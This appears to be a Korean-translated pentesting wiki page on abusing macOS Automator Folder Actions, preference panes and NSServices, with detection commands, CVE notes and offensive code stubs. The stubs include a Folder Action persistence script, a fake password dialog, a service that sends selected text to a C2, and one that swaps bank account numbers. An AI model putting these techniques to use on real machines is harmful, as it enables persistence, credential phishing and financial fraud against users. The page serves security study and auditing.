# <span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>macOS Automator, 환경설정 패널 및 NSServices 악용

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Automator 동작 및 워크플로

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

**Automator**는 macOS의 시각적 자동화 도구입니다. **동작** (`.workflow` 번들)으로 구성된 **워크플로** (`.action` 번들)를 실행합니다. Automator는 **폴더 동작**, **빠른 동작** 및 **단축어** 통합 기능도 지원합니다. 최신 macOS에서는 워크플로를 **단축어로 가져올 수도** 있습니다. 따라서 동일한 악성 로직이 Finder 빠른 동작, `~/Library/Services/`에 있는 사용자 서비스 또는 기존 Automator 동작을 기반으로 하는 단축어 형태로 나타날 수 있습니다.

Automator 동작은 워크플로 실행 시 Automator 런타임에 로드되는 **플러그인**입니다. 다음 작업을 수행할 수 있습니다.
- 임의의 셸 스크립트 실행
- 파일 및 데이터 처리
- AppleScript를 통해 애플리케이션과 상호작용
- 복잡한 자동화를 위해 여러 동작 연결

### <span class="translation-source-anchor" id="why-this-matters"></span>중요한 이유

> [!WARNING]
> Automator 워크플로는 **사회공학적 기법을 통해** 실행되도록 유도할 수 있습니다. 일반 문서 파일처럼 보이기 때문입니다. `.workflow` 번들에는 워크플로가 실행될 때 작동하는 셸 명령이 포함될 수 있습니다. 폴더 동작과 결합하면 파일 이벤트에 반응해 실행되는 **자동 지속성**을 제공합니다. 최근 Gatekeeper 수정 사항은 **앱 번들에 포함된 빠른 동작** (`Contents/PlugIns/*.workflow`)도 무해한 데이터가 아닌 실행 가능한 콘텐츠로 취급해야 한다는 점을 보여주었습니다.

### <span class="translation-source-anchor" id="discovery"></span>발견

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>공격: 사회공학적 기법을 이용한 워크플로

대부분의 사용자에게 `.workflow` 번들은 일반 문서 파일처럼 보입니다.

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>공격: 폴더 동작을 이용한 지속성

폴더 동작은 모니터링 중인 폴더에 파일이 추가되면 워크플로를 자동으로 실행합니다.

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> 폴더 동작은 재부팅 후에도 유지되며 알림 없이 실행됩니다. `~/Downloads`에 폴더 동작을 설정하면 **다운로드한 모든 파일이 페이로드를 트리거합니다** . Safari, Chrome, AirDrop 및 이메일 첨부 파일에서 받은 파일도 포함됩니다. 또한 `System Events`는 기본 `~/Library/Scripts/Folder Action Scripts` 경로 밖의 스크립트를 대상으로 하는 폴더 동작도 등록할 수 있으므로, 지정된 경로 외부의 스크립트도 찾아볼 가치가 있습니다. 관련 TCC 영향은 [TCC 페이지](../macos-security-protections/macos-tcc/README.md)를 확인하세요.

---

## <span class="translation-source-anchor" id="preference-panes"></span>환경설정 패널

### <span class="translation-source-anchor" id="basic-information-1"></span>기본 정보

환경설정 패널(`.prefPane` 번들)은 **시스템 설정** (이전 명칭: 시스템 환경설정)에서 로드하는 플러그인입니다. 시스템 기능이나 타사 기능을 위한 구성 UI 패널을 제공합니다. 이전 시스템에서는 `System Preferences`이 패널을 직접 로드했습니다. 최신 버전에서는 일반적으로 시스템 설정에서 시작한 **레거시 로더 XPC 서비스**가 타사 패널을 중개합니다.

### <span class="translation-source-anchor" id="why-this-matters-1"></span>중요한 이유

- 환경설정 패널은 시스템 설정/시스템 환경설정이 생성한 **신뢰된 호스트 프로세스**에서 실행됩니다.
- 최신 시스템에서는 해당 호스트가 **`legacyLoader` XPC 서비스**일 수 있으므로, 중요한 경계는 여전히 **신뢰된 Apple UI 프로세스 -> 타사 코드 로드**입니다.
- 타사 환경설정 패널은 **호스트 프로세스의 보안 컨텍스트**와 해당 UI에 부여된 사용자의 신뢰를 물려받습니다.
- 사용자는 환경설정 패널을 **두 번 클릭**하여 설치합니다. 이는 손쉬운 사회공학 수법입니다.
- 설치된 패널은 **지속적으로 유지**되며, 시스템 설정에서 해당 패널을 열 때마다 로드됩니다.

### <span class="translation-source-anchor" id="discovery-1"></span>발견

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>공격: 권한 컨텍스트 하이재킹

악성 환경설정 패널은 **패널 호스트의** 보안 컨텍스트를 물려받습니다(과거에는 `System Preferences`, 최신 버전에서는 대개 `System Settings`이 실행하는 `legacyLoader` 도우미):

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="attack-persistence-via-installation"></span>공격: 설치를 통한 지속성 확보

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>공격: UI 피싱

환경설정 패널은 정상적인 시스템 UI 패널을 흉내 내어 **자격 증명을 피싱**할 수 있습니다:

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>기본 정보

**NSServices**를 사용하면 앱이 **서비스 메뉴** (마우스 오른쪽 버튼 클릭 → 서비스)를 통해 다른 앱에 기능을 제공할 수 있습니다. 사용자가 텍스트나 데이터를 선택해 서비스를 실행하면 선택한 데이터가 처리를 위해 **서비스 제공자에게 전송**됩니다.

서비스는 앱의 `Info.plist`에 있는 `NSServices` 키 아래에 선언하고 페이스트보드 서버(`pbs`)에 등록합니다. macOS는 또한 어떤 서비스를 표시할지, 샌드박스된 호출자에게 추가 경고를 표시할지 결정하는 **서비스 캐시**와 **제한 정책**을 유지합니다.

### <span class="translation-source-anchor" id="why-this-matters-2"></span>중요한 이유

- 서비스는 **앱 간 데이터 흐름**을 통해 모든 앱에서 선택한 텍스트를 서비스로 전송받습니다.
- 악성 서비스가 암호 관리자, 이메일 클라이언트, 금융 앱의 데이터를 탈취합니다
- 서비스는 호출 애플리케이션에 **수정된 데이터를 반환할 수 있습니다** (선택 작업에서의 중간자 공격).
- 서비스 이름을 정당한 기능처럼 보이도록 꾸밀 수 있습니다("텍스트 서식", "선택 항목 암호화", "공유").
- 선택 사항인 `NSRestricted` 플래그는 보안상 중요합니다. 제한되지 않은 것으로 표시된 서비스는 샌드박스 앱이 호출해도 macOS가 탈출 위험이 있는 서비스에 대해 표시하는 경고가 나타나지 않을 수 있습니다<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>발견

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>공격: 데이터 가로채기 서비스

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>공격: 데이터 변조(중간자 공격)

서비스는 정당한 기능을 제공하는 것처럼 보이면서 **반환 데이터를 수정할 수 있습니다** :

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>제한된 서비스 및 최신 악용 사례

Apple은 서비스 정의별로 선택 사항인 `NSRestricted` 불리언 값을 지원합니다. 이 값을 설정하면 서비스가 샌드박스 앱의 **샌드박스 또는 개인정보 보호 경계 탈출**을 도울 수 있으므로 macOS가 해당 서비스를 호출하는 앱에 경고를 표시합니다. 공격 관점에서는 다음 두 가지 감사 경로가 유용합니다:

- Apple 이벤트, 파일 접근 또는 기타 권한이 필요한 작업을 중개하는데도 **제한된 것으로 표시되지 않은 서드파티 서비스**를 찾습니다.
- 강력한 권한을 가진 **가치가 높은 내장 서비스** (예: 스크립트 편집기 또는 Finder 기반 도우미가 제공하는 서비스)를 찾고, 사용자 상호작용만으로 이를 데이터 접근 수단으로 바꿀 수 있는지 확인합니다.

최근의 좋은 사례는 **CVE-2022-48574**입니다. 이 취약점에서는 Services 메커니즘을 악용해 **예상된 확인 절차 없이 TCC로 보호되는 사용자 파일에 접근할 수 있었습니다**. 이 버그는 수정되었지만, 위협 모델링에는 여전히 이 기법이 유용합니다. 호출자를 대신해 파일 접근이나 자동화 요청을 전달하는 서비스는 모두 동일한 수준으로 면밀히 살펴봐야 합니다.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>최근 보안 참고 사항

- **빠른 동작은 실행 가능한 콘텐츠입니다**: Apple은 2024년에 앱에 포함된 Automator 빠른 동작이 일반적인 평가 절차 없이 실행될 수 있는 Gatekeeper 우회 취약점을 수정했습니다. 앱을 감사할 때는 `Contents/PlugIns/*.workflow/Contents/document.wflow`를 도우미 스크립트나 로그인 항목과 마찬가지로 꼼꼼히 살펴보세요. [Gatekeeper 페이지](../macos-security-protections/macos-gatekeeper.md)를 참조하세요.<sup>[[1]](#references)</sup>
- **단축어는 레거시 Automator 동작을 이어받을 수 있습니다**: Apple은 서드파티 단축어가 **레거시 Automator 동작**을 사용해 예상된 권한 부여 절차 없이 Apple 이벤트를 전송하는 사례가 발견된 후, 사용자 동의를 구하는 추가 확인 창도 도입했습니다. 가져온 워크플로와 단축어 번들에서 `Run AppleScript`, `Run Shell Script` 및 이와 유사한 브리지 동작을 확인해야 합니다. [TCC 페이지](../macos-security-protections/macos-tcc/README.md)를 참조하세요.<sup>[[3]](#references)</sup>
- **Automator는 여전히 유효한 개인정보 보호 경계입니다**: Apple은 2025년에 보호된 사용자 데이터 접근과 관련된 Automator 수정 사항을 추가로 배포했습니다. Automator가 레거시 기능이라고 해도 워크플로 실행기, 빠른 동작 호스트 또는 자동화 브리지는 오래된 코드가 아니라 현재의 공격 표면으로 취급해야 합니다.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>기법 간 공격 연쇄

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Automator 폴더 동작 → 자격 증명 탈취

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>환경설정 패널 → TCC 권한 상승

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → 암호 관리자 탈취

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple — macOS Ventura 13.7, Sonoma 14.7 및 Sequoia 15의 보안 콘텐츠 정보](https://support.apple.com/en-us/121238)
- [2] [Moonlock — macOS에서 NSServices 익스플로잇이 작동한 방식](https://moonlock.com/nsservices-macos)
- [3] [Apple — macOS Sonoma 14.6의 보안 콘텐츠 정보(CVE-2024-40834)](https://support.apple.com/en-us/120911)
- [4] [Apple — macOS Sequoia 15.4의 보안 콘텐츠 정보(CVE-2025-30460)](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
